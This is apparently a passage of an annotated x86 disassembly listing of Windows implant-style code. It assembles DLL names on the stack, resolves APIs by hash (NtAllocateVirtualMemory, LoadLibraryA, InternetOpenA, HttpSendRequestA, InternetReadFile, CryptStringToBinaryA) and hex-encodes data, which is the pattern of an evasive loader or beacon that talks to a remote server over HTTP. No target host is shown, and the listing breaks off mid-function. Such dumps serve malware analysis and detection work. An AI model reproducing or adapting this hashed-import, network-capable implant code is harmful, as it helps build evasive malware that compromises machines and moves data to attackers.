00000d92: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00000d96: 89 54 24 08                mov dword ptr [esp + 8], edx
00000d9a: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00000da2: 8b 41 30                   mov eax, dword ptr [ecx + 0x30]
00000da5: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000da8: 89 04 24                   mov dword ptr [esp], eax
00000dab: ff 93 94 00 00 00          call dword ptr [ebx + 0x94]
00000db1: 83 ec 10                   sub esp, 0x10
00000db4: 89 44 24 44                mov dword ptr [esp + 0x44], eax
00000db8: 8b 54 24 5c                mov edx, dword ptr [esp + 0x5c]
00000dbc: 01 f0                      add eax, esi
00000dbe: 89 7c 24 04                mov dword ptr [esp + 4], edi
00000dc2: 89 04 24                   mov dword ptr [esp], eax
00000dc5: 89 54 24 08                mov dword ptr [esp + 8], edx
00000dc9: e8 82 16 00 00             call 0x2450
00000dce: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00000dd4: 89 7c 24 08                mov dword ptr [esp + 8], edi
00000dd8: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000de0: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00000de3: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000de6: 89 04 24                   mov dword ptr [esp], eax
00000de9: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
00000def: 83 ec 0c                   sub esp, 0xc
00000df2: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00000df6: 03 74 24 5c                add esi, dword ptr [esp + 0x5c]
00000dfa: c6 04 30 00                mov byte ptr [eax + esi], 0
00000dfe: 8d 44 24 50                lea eax, [esp + 0x50]
00000e02: c7 44 24 50 00 00 00 00    mov dword ptr [esp + 0x50], 0
00000e0a: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
00000e12: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00000e1a: 89 44 24 04                mov dword ptr [esp + 4], eax
00000e1e: 89 2c 24                   mov dword ptr [esp], ebp
00000e21: ff 93 00 01 00 00          call dword ptr [ebx + 0x100]
00000e27: 83 ec 10                   sub esp, 0x10
00000e2a: 85 c0                      test eax, eax
00000e2c: 0f 84 ca 00 00 00          je 0xefc
00000e32: 8b 44 24 50                mov eax, dword ptr [esp + 0x50]
00000e36: 85 c0                      test eax, eax
00000e38: 0f 84 be 00 00 00          je 0xefc
00000e3e: 83 c0 01                   add eax, 1
00000e41: 64 8b 15 18 00 00 00       mov edx, dword ptr fs:[0x18]
00000e48: 89 44 24 08                mov dword ptr [esp + 8], eax
00000e4c: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00000e54: 8b 42 30                   mov eax, dword ptr [edx + 0x30]
00000e57: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000e5a: 89 04 24                   mov dword ptr [esp], eax
00000e5d: ff 93 90 00 00 00          call dword ptr [ebx + 0x90]
00000e63: 83 ec 0c                   sub esp, 0xc
00000e66: 89 c7                      mov edi, eax
00000e68: 8d 44 24 5c                lea eax, [esp + 0x5c]
00000e6c: 89 7c 24 04                mov dword ptr [esp + 4], edi
00000e70: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00000e74: 8b 44 24 50                mov eax, dword ptr [esp + 0x50]
00000e78: 89 2c 24                   mov dword ptr [esp], ebp
00000e7b: 89 44 24 08                mov dword ptr [esp + 8], eax
00000e7f: ff 93 04 01 00 00          call dword ptr [ebx + 0x104]
00000e85: 83 ec 10                   sub esp, 0x10
00000e88: 85 c0                      test eax, eax
00000e8a: 74 4c                      je 0xed8
00000e8c: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
00000e90: 85 c0                      test eax, eax
00000e92: 74 44                      je 0xed8
00000e94: 8b 54 24 44                mov edx, dword ptr [esp + 0x44]
00000e98: 01 f0                      add eax, esi
00000e9a: 85 d2                      test edx, edx
00000e9c: 0f 85 e6 fe ff ff          jne 0xd88
00000ea2: 83 c0 02                   add eax, 2
00000ea5: 64 8b 15 18 00 00 00       mov edx, dword ptr fs:[0x18]
00000eac: 89 44 24 08                mov dword ptr [esp + 8], eax
00000eb0: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00000eb8: 8b 42 30                   mov eax, dword ptr [edx + 0x30]
00000ebb: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000ebe: 89 04 24                   mov dword ptr [esp], eax
00000ec1: ff 93 90 00 00 00          call dword ptr [ebx + 0x90]
00000ec7: 83 ec 0c                   sub esp, 0xc
00000eca: 89 44 24 44                mov dword ptr [esp + 0x44], eax
00000ece: e9 e5 fe ff ff             jmp 0xdb8
00000ed3: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00000ed7: 90                         nop
00000ed8: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00000ede: 89 7c 24 08                mov dword ptr [esp + 8], edi
00000ee2: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000eea: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00000eed: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000ef0: 89 04 24                   mov dword ptr [esp], eax
00000ef3: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
00000ef9: 83 ec 0c                   sub esp, 0xc
00000efc: 8b 43 44                   mov eax, dword ptr [ebx + 0x44]
00000eff: 8b 53 48                   mov edx, dword ptr [ebx + 0x48]
00000f02: 8b 4c 24 44                mov ecx, dword ptr [esp + 0x44]
00000f06: 85 c0                      test eax, eax
00000f08: 75 08                      jne 0xf12
00000f0a: 85 d2                      test edx, edx
00000f0c: 0f 84 9b 02 00 00          je 0x11ad
00000f12: 89 4c 24 08                mov dword ptr [esp + 8], ecx
00000f16: 89 54 24 04                mov dword ptr [esp + 4], edx
00000f1a: 89 04 24                   mov dword ptr [esp], eax
00000f1d: e8 8e f3 ff ff             call 0x2b0
00000f22: 89 c7                      mov edi, eax
00000f24: 85 c0                      test eax, eax
00000f26: 0f 84 b7 00 00 00          je 0xfe3
00000f2c: 89 04 24                   mov dword ptr [esp], eax
00000f2f: e8 fc 15 00 00             call 0x2530
00000f34: 89 c6                      mov esi, eax
00000f36: 8d 56 01                   lea edx, [esi + 1]
00000f39: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00000f3f: 89 54 24 08                mov dword ptr [esp + 8], edx
00000f43: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00000f4b: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00000f4e: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000f51: 89 04 24                   mov dword ptr [esp], eax
00000f54: ff 93 90 00 00 00          call dword ptr [ebx + 0x90]
00000f5a: 83 ec 0c                   sub esp, 0xc
00000f5d: 89 74 24 08                mov dword ptr [esp + 8], esi
00000f61: 89 7c 24 04                mov dword ptr [esp + 4], edi
00000f65: 89 04 24                   mov dword ptr [esp], eax
00000f68: 89 44 24 3c                mov dword ptr [esp + 0x3c], eax
00000f6c: e8 df 14 00 00             call 0x2450
00000f71: 8b 4c 24 44                mov ecx, dword ptr [esp + 0x44]
00000f75: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00000f7b: 89 4c 24 08                mov dword ptr [esp + 8], ecx
00000f7f: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000f87: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00000f8a: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000f8d: 89 04 24                   mov dword ptr [esp], eax
00000f90: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
00000f96: 83 ec 0c                   sub esp, 0xc
00000f99: 8b 54 24 3c                mov edx, dword ptr [esp + 0x3c]
00000f9d: 8d 44 24 44                lea eax, [esp + 0x44]
00000fa1: 89 1c 24                   mov dword ptr [esp], ebx
00000fa4: 89 44 24 08                mov dword ptr [esp + 8], eax
00000fa8: 89 54 24 04                mov dword ptr [esp + 4], edx
00000fac: c7 44 24 44 00 00 00 00    mov dword ptr [esp + 0x44], 0
00000fb4: e8 f7 10 00 00             call 0x20b0
00000fb9: 8b 54 24 3c                mov edx, dword ptr [esp + 0x3c]
00000fbd: 89 c6                      mov esi, eax
00000fbf: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00000fc5: 89 54 24 08                mov dword ptr [esp + 8], edx
00000fc9: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00000fd1: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00000fd4: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00000fd7: 89 04 24                   mov dword ptr [esp], eax
00000fda: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
00000fe0: 83 ec 0c                   sub esp, 0xc
00000fe3: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00000fe7: c7 44 24 10 08 00 00 00    mov dword ptr [esp + 0x10], 8
00000fef: 8b 53 68                   mov edx, dword ptr [ebx + 0x68]
00000ff2: 89 44 24 04                mov dword ptr [esp + 4], eax
00000ff6: 89 04 24                   mov dword ptr [esp], eax
00000ff9: 89 54 24 0c                mov dword ptr [esp + 0xc], edx
00000ffd: 89 74 24 08                mov dword ptr [esp + 8], esi
00001001: e8 3a f0 ff ff             call 0x40
00001006: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
0000100a: 89 73 70                   mov dword ptr [ebx + 0x70], esi
0000100d: 89 43 6c                   mov dword ptr [ebx + 0x6c], eax
00001010: 89 2c 24                   mov dword ptr [esp], ebp
00001013: ff 93 08 01 00 00          call dword ptr [ebx + 0x108]
00001019: 83 ec 04                   sub esp, 4
0000101c: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00001020: 89 04 24                   mov dword ptr [esp], eax
00001023: ff 93 08 01 00 00          call dword ptr [ebx + 0x108]
00001029: 83 ec 04                   sub esp, 4
0000102c: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00001030: 89 04 24                   mov dword ptr [esp], eax
00001033: ff 93 08 01 00 00          call dword ptr [ebx + 0x108]
00001039: 83 ec 04                   sub esp, 4
0000103c: 8b 54 24 48                mov edx, dword ptr [esp + 0x48]
00001040: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001046: 89 54 24 08                mov dword ptr [esp + 8], edx
0000104a: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001052: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001055: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001058: 89 04 24                   mov dword ptr [esp], eax
0000105b: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
00001061: 83 ec 0c                   sub esp, 0xc
00001064: 8b 4c 24 30                mov ecx, dword ptr [esp + 0x30]
00001068: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
0000106e: 89 4c 24 08                mov dword ptr [esp + 8], ecx
00001072: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
0000107a: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
0000107d: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001080: 89 04 24                   mov dword ptr [esp], eax
00001083: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
00001089: 83 ec 0c                   sub esp, 0xc
0000108c: 8b 4c 24 28                mov ecx, dword ptr [esp + 0x28]
00001090: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001096: 89 4c 24 08                mov dword ptr [esp + 8], ecx
0000109a: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000010a2: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
000010a5: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000010a8: 89 04 24                   mov dword ptr [esp], eax
000010ab: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
000010b1: 83 ec 0c                   sub esp, 0xc
000010b4: 8b 4c 24 2c                mov ecx, dword ptr [esp + 0x2c]
000010b8: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
000010be: 89 4c 24 08                mov dword ptr [esp + 8], ecx
000010c2: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000010ca: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
000010cd: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000010d0: 89 04 24                   mov dword ptr [esp], eax
000010d3: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
000010d9: 83 ec 0c                   sub esp, 0xc
000010dc: 83 c4 7c                   add esp, 0x7c
000010df: 5b                         pop ebx
000010e0: 5e                         pop esi
000010e1: 5f                         pop edi
000010e2: 5d                         pop ebp
000010e3: c3                         ret
000010e4: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
000010e8: 8d 44 24 48                lea eax, [esp + 0x48]
000010ec: 89 74 24 08                mov dword ptr [esp + 8], esi
000010f0: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000010f4: 8b 44 24 2c                mov eax, dword ptr [esp + 0x2c]
000010f8: 89 1c 24                   mov dword ptr [esp], ebx
000010fb: 89 44 24 04                mov dword ptr [esp + 4], eax
000010ff: e8 5c 12 00 00             call 0x2360
00001104: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
00001108: e9 03 fa ff ff             jmp 0xb10
0000110d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001110: 01 ff                      add edi, edi
00001112: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001118: 89 7c 24 08                mov dword ptr [esp + 8], edi
0000111c: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00001124: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001127: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
0000112a: 89 04 24                   mov dword ptr [esp], eax
0000112d: ff 93 90 00 00 00          call dword ptr [ebx + 0x90]
00001133: 83 ec 0c                   sub esp, 0xc
00001136: 89 44 24 48                mov dword ptr [esp + 0x48], eax
0000113a: c7 44 24 5c 25 30 32 78    mov dword ptr [esp + 0x5c], 0x78323025   ; literal "%02x"
00001142: c6 44 24 60 00             mov byte ptr [esp + 0x60], 0
00001147: 85 f6                      test esi, esi
00001149: 0f 84 c1 f9 ff ff          je 0xb10
0000114f: 31 ed                      xor ebp, ebp
00001151: 8d 7c 24 5c                lea edi, [esp + 0x5c]
00001155: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001158: 8b 4c 24 2c                mov ecx, dword ptr [esp + 0x2c]
0000115c: 8d 04 68                   lea eax, [eax + ebp*2]
0000115f: 0f b6 0c 29                movzx ecx, byte ptr [ecx + ebp]
00001163: 83 c5 01                   add ebp, 1
00001166: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000116a: 89 04 24                   mov dword ptr [esp], eax
0000116d: 89 4c 24 08                mov dword ptr [esp + 8], ecx
00001171: ff 93 88 00 00 00          call dword ptr [ebx + 0x88]
00001177: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
0000117b: 39 f5                      cmp ebp, esi
0000117d: 75 d9                      jne 0x1158
0000117f: e9 8c f9 ff ff             jmp 0xb10
00001184: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001188: 8d 44 24 48                lea eax, [esp + 0x48]
0000118c: 89 74 24 08                mov dword ptr [esp + 8], esi
00001190: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00001194: 8b 44 24 2c                mov eax, dword ptr [esp + 0x2c]
00001198: 89 1c 24                   mov dword ptr [esp], ebx
0000119b: 89 44 24 04                mov dword ptr [esp + 4], eax
0000119f: e8 1c 10 00 00             call 0x21c0
000011a4: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
000011a8: e9 63 f9 ff ff             jmp 0xb10
000011ad: 8d 44 24 5c                lea eax, [esp + 0x5c]
000011b1: 89 4c 24 04                mov dword ptr [esp + 4], ecx
000011b5: 89 44 24 08                mov dword ptr [esp + 8], eax
000011b9: 89 1c 24                   mov dword ptr [esp], ebx
000011bc: c7 44 24 5c 00 00 00 00    mov dword ptr [esp + 0x5c], 0
000011c4: e8 e7 0e 00 00             call 0x20b0
000011c9: 8b 54 24 44                mov edx, dword ptr [esp + 0x44]
000011cd: 89 c6                      mov esi, eax
000011cf: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
000011d5: 89 54 24 08                mov dword ptr [esp + 8], edx
000011d9: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000011e1: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
000011e4: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000011e7: 89 04 24                   mov dword ptr [esp], eax
000011ea: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
000011f0: 83 ec 0c                   sub esp, 0xc
000011f3: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
000011f7: 89 44 24 44                mov dword ptr [esp + 0x44], eax
000011fb: e9 e7 fd ff ff             jmp 0xfe7
00001200: 55                         push ebp
00001201: ba 77 69 00 00             mov edx, 0x6977
00001206: b9 63 72 00 00             mov ecx, 0x7263
0000120b: bd 32 2e 00 00             mov ebp, 0x2e32
00001210: 57                         push edi
00001211: 56                         push esi
00001212: 53                         push ebx
00001213: bb 74 2e 00 00             mov ebx, 0x2e74
00001218: 83 ec 7c                   sub esp, 0x7c
0000121b: 8b 84 24 04 01 00 00       mov eax, dword ptr [esp + 0x104]
00001222: c7 44 24 04 f4 ba fd 45    mov dword ptr [esp + 4], 0x45fdbaf4   ; API hash 0x45fdbaf4 -> RtlExitUserThread
0000122a: 66 89 54 24 58             mov word ptr [esp + 0x58], dx
0000122f: 8b b4 24 a8 01 00 00       mov esi, dword ptr [esp + 0x1a8]
00001236: 89 44 24 08                mov dword ptr [esp + 8], eax
0000123a: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001241: 8b bc 24 a4 01 00 00       mov edi, dword ptr [esp + 0x1a4]
00001248: 89 04 24                   mov dword ptr [esp], eax
0000124b: 66 89 4c 24 64             mov word ptr [esp + 0x64], cx
00001250: e8 bb f1 ff ff             call 0x410
; --- wait logic: lazy-resolve WaitForSingleObject (API hash 0x7bd7a4ab) ---
00001255: c7 44 24 04 ab a4 d7 7b    mov dword ptr [esp + 4], 0x7bd7a4ab   ; API hash 0x7bd7a4ab -> WaitForSingleObject
0000125d: 89 84 24 1c 01 00 00       mov dword ptr [esp + 0x11c], eax
00001264: 8b 84 24 08 01 00 00       mov eax, dword ptr [esp + 0x108]
0000126b: 89 44 24 08                mov dword ptr [esp + 8], eax
0000126f: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001276: 89 04 24                   mov dword ptr [esp], eax
00001279: e8 92 f1 ff ff             call 0x410
0000127e: c7 44 24 04 11 15 41 df    mov dword ptr [esp + 4], 0xdf411511   ; API hash 0xdf411511 -> NtAllocateVirtualMemory
00001286: 89 84 24 10 01 00 00       mov dword ptr [esp + 0x110], eax
0000128d: b8 6e 69 00 00             mov eax, 0x696e
00001292: 66 89 44 24 5a             mov word ptr [esp + 0x5a], ax
00001297: b8 79 70 00 00             mov eax, 0x7079
0000129c: 66 89 44 24 66             mov word ptr [esp + 0x66], ax
000012a1: 8b 84 24 04 01 00 00       mov eax, dword ptr [esp + 0x104]
000012a8: 66 89 5c 24 5e             mov word ptr [esp + 0x5e], bx
000012ad: 89 44 24 08                mov dword ptr [esp + 8], eax
000012b1: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000012b8: 89 04 24                   mov dword ptr [esp], eax
000012bb: 66 89 6c 24 6a             mov word ptr [esp + 0x6a], bp
000012c0: c6 44 24 60 64             mov byte ptr [esp + 0x60], 0x64
000012c5: c6 44 24 6c 64             mov byte ptr [esp + 0x6c], 0x64
000012ca: e8 41 f1 ff ff             call 0x410
000012cf: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
000012d7: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000012df: 89 04 24                   mov dword ptr [esp], eax
000012e2: 89 84 24 2c 01 00 00       mov dword ptr [esp + 0x12c], eax
000012e9: e8 42 f5 ff ff             call 0x830
000012ee: 66 89 84 24 48 01 00 00    mov word ptr [esp + 0x148], ax
000012f6: 8b 84 24 2c 01 00 00       mov eax, dword ptr [esp + 0x12c]
000012fd: 89 04 24                   mov dword ptr [esp], eax
00001300: e8 4b f3 ff ff             call 0x650
00001305: c7 44 24 04 97 ed 11 d8    mov dword ptr [esp + 4], 0xd811ed97   ; API hash 0xd811ed97 -> RtlAllocateHeap
0000130d: 89 84 24 54 01 00 00       mov dword ptr [esp + 0x154], eax
00001314: b8 6c 6c 00 00             mov eax, 0x6c6c
00001319: 66 89 44 24 61             mov word ptr [esp + 0x61], ax
0000131e: b8 6c 6c 00 00             mov eax, 0x6c6c
00001323: 66 89 44 24 6d             mov word ptr [esp + 0x6d], ax
00001328: 8b 84 24 04 01 00 00       mov eax, dword ptr [esp + 0x104]
0000132f: c6 44 24 63 00             mov byte ptr [esp + 0x63], 0
00001334: 89 44 24 08                mov dword ptr [esp + 8], eax
00001338: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000133f: 89 04 24                   mov dword ptr [esp], eax
00001342: c6 44 24 6f 00             mov byte ptr [esp + 0x6f], 0
00001347: e8 c4 f0 ff ff             call 0x410
0000134c: c7 44 24 04 18 d4 5c cf    mov dword ptr [esp + 4], 0xcf5cd418   ; API hash 0xcf5cd418 -> RtlReAllocateHeap
00001354: 89 84 24 20 01 00 00       mov dword ptr [esp + 0x120], eax
0000135b: 8b 84 24 04 01 00 00       mov eax, dword ptr [esp + 0x104]
00001362: 89 44 24 08                mov dword ptr [esp + 8], eax
00001366: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000136d: 89 04 24                   mov dword ptr [esp], eax
00001370: e8 9b f0 ff ff             call 0x410
00001375: c7 44 24 04 c1 6b 84 96    mov dword ptr [esp + 4], 0x96846bc1   ; API hash 0x96846bc1 -> LoadLibraryA
0000137d: 89 84 24 24 01 00 00       mov dword ptr [esp + 0x124], eax
00001384: 8b 84 24 08 01 00 00       mov eax, dword ptr [esp + 0x108]
0000138b: 89 44 24 08                mov dword ptr [esp + 8], eax
0000138f: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001396: 89 04 24                   mov dword ptr [esp], eax
00001399: e8 72 f0 ff ff             call 0x410
0000139e: ba 6e 65 00 00             mov edx, 0x656e
000013a3: b9 74 33 00 00             mov ecx, 0x3374
000013a8: 66 89 54 24 5c             mov word ptr [esp + 0x5c], dx
000013ad: 8d 54 24 58                lea edx, [esp + 0x58]
000013b1: 66 89 4c 24 68             mov word ptr [esp + 0x68], cx
000013b6: 89 14 24                   mov dword ptr [esp], edx
000013b9: 89 84 24 14 01 00 00       mov dword ptr [esp + 0x114], eax
000013c0: ff d0                      call eax
000013c2: 83 ec 04                   sub esp, 4
000013c5: 89 c3                      mov ebx, eax
000013c7: 8d 44 24 64                lea eax, [esp + 0x64]
000013cb: 89 04 24                   mov dword ptr [esp], eax
000013ce: ff 94 24 14 01 00 00       call dword ptr [esp + 0x114]
000013d5: 83 ec 04                   sub esp, 4
000013d8: 89 c5                      mov ebp, eax
000013da: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000013e1: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000013e5: c7 44 24 04 c1 71 82 3a    mov dword ptr [esp + 4], 0x3a8271c1   ; API hash 0x3a8271c1 -> InternetOpenA
000013ed: 89 04 24                   mov dword ptr [esp], eax
000013f0: e8 1b f0 ff ff             call 0x410
000013f5: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000013f9: 89 84 24 78 01 00 00       mov dword ptr [esp + 0x178], eax
00001400: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001407: c7 44 24 04 76 11 4b 4d    mov dword ptr [esp + 4], 0x4d4b1176   ; API hash 0x4d4b1176 -> InternetConnectA
0000140f: 89 04 24                   mov dword ptr [esp], eax
00001412: e8 f9 ef ff ff             call 0x410
00001417: 89 5c 24 08                mov dword ptr [esp + 8], ebx
0000141b: 89 84 24 7c 01 00 00       mov dword ptr [esp + 0x17c], eax
00001422: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001429: c7 44 24 04 94 45 5d 81    mov dword ptr [esp + 4], 0x815d4594   ; API hash 0x815d4594 -> HttpOpenRequestA
00001431: 89 04 24                   mov dword ptr [esp], eax
00001434: e8 d7 ef ff ff             call 0x410
00001439: 89 5c 24 08                mov dword ptr [esp + 8], ebx
0000143d: 89 84 24 80 01 00 00       mov dword ptr [esp + 0x180], eax
00001444: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000144b: c7 44 24 04 9d 0e 85 4e    mov dword ptr [esp + 4], 0x4e850e9d   ; API hash 0x4e850e9d -> InternetSetOptionA
00001453: 89 04 24                   mov dword ptr [esp], eax
00001456: e8 b5 ef ff ff             call 0x410
0000145b: 89 5c 24 08                mov dword ptr [esp + 8], ebx
0000145f: 89 84 24 84 01 00 00       mov dword ptr [esp + 0x184], eax
00001466: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000146d: c7 44 24 04 00 e2 bf f4    mov dword ptr [esp + 4], 0xf4bfe200   ; API hash 0xf4bfe200 -> HttpAddRequestHeadersA
00001475: 89 04 24                   mov dword ptr [esp], eax
00001478: e8 93 ef ff ff             call 0x410
0000147d: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001481: 89 84 24 88 01 00 00       mov dword ptr [esp + 0x188], eax
00001488: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000148f: c7 44 24 04 45 50 85 ec    mov dword ptr [esp + 4], 0xec855045   ; API hash 0xec855045 -> HttpSendRequestA
00001497: 89 04 24                   mov dword ptr [esp], eax
0000149a: e8 71 ef ff ff             call 0x410
0000149f: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000014a3: 89 84 24 8c 01 00 00       mov dword ptr [esp + 0x18c], eax
000014aa: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000014b1: c7 44 24 04 53 e1 56 f7    mov dword ptr [esp + 4], 0xf756e153   ; API hash 0xf756e153 -> InternetQueryDataAvailable
000014b9: 89 04 24                   mov dword ptr [esp], eax
000014bc: e8 4f ef ff ff             call 0x410
000014c1: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000014c5: 89 84 24 90 01 00 00       mov dword ptr [esp + 0x190], eax
000014cc: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000014d3: c7 44 24 04 24 5b b9 00    mov dword ptr [esp + 4], 0xb95b24   ; API hash 0x00b95b24 -> InternetReadFile
000014db: 89 04 24                   mov dword ptr [esp], eax
000014de: e8 2d ef ff ff             call 0x410
000014e3: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000014e7: 89 84 24 94 01 00 00       mov dword ptr [esp + 0x194], eax
000014ee: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000014f5: c7 44 24 04 c8 0a 9b ce    mov dword ptr [esp + 4], 0xce9b0ac8   ; API hash 0xce9b0ac8 -> InternetCloseHandle
000014fd: 89 04 24                   mov dword ptr [esp], eax
00001500: e8 0b ef ff ff             call 0x410
00001505: 89 6c 24 08                mov dword ptr [esp + 8], ebp
00001509: 89 84 24 98 01 00 00       mov dword ptr [esp + 0x198], eax
00001510: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001517: c7 44 24 04 8a e2 cf 62    mov dword ptr [esp + 4], 0x62cfe28a   ; API hash 0x62cfe28a -> CryptStringToBinaryA
0000151f: 89 04 24                   mov dword ptr [esp], eax
00001522: e8 e9 ee ff ff             call 0x410
00001527: 89 6c 24 08                mov dword ptr [esp + 8], ebp
0000152b: 89 84 24 9c 01 00 00       mov dword ptr [esp + 0x19c], eax
00001532: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001539: c7 44 24 04 a7 d2 d2 0f    mov dword ptr [esp + 4], 0xfd2d2a7   ; API hash 0x0fd2d2a7 -> CryptBinaryToStringA
00001541: 89 04 24                   mov dword ptr [esp], eax
00001544: e8 c7 ee ff ff             call 0x410
00001549: 8d 56 01                   lea edx, [esi + 1]
0000154c: 89 84 24 a0 01 00 00       mov dword ptr [esp + 0x1a0], eax
00001553: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001559: 89 54 24 08                mov dword ptr [esp + 8], edx
0000155d: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00001565: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001568: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
0000156b: 89 04 24                   mov dword ptr [esp], eax
0000156e: ff 94 24 20 01 00 00       call dword ptr [esp + 0x120]
00001575: 89 c3                      mov ebx, eax
00001577: 8d 46 f8                   lea eax, [esi - 8]
0000157a: 83 ec 0c                   sub esp, 0xc
0000157d: 8d 0c 07                   lea ecx, [edi + eax]
00001580: 89 44 24 08                mov dword ptr [esp + 8], eax
00001584: 89 4c 24 0c                mov dword ptr [esp + 0xc], ecx
00001588: 89 3c 24                   mov dword ptr [esp], edi
0000158b: 8d 7c 24 48                lea edi, [esp + 0x48]
0000158f: c7 44 24 10 08 00 00 00    mov dword ptr [esp + 0x10], 8
00001597: 89 5c 24 04                mov dword ptr [esp + 4], ebx
0000159b: 89 4c 24 24                mov dword ptr [esp + 0x24], ecx
0000159f: e8 9c ea ff ff             call 0x40
000015a4: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000015ab: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
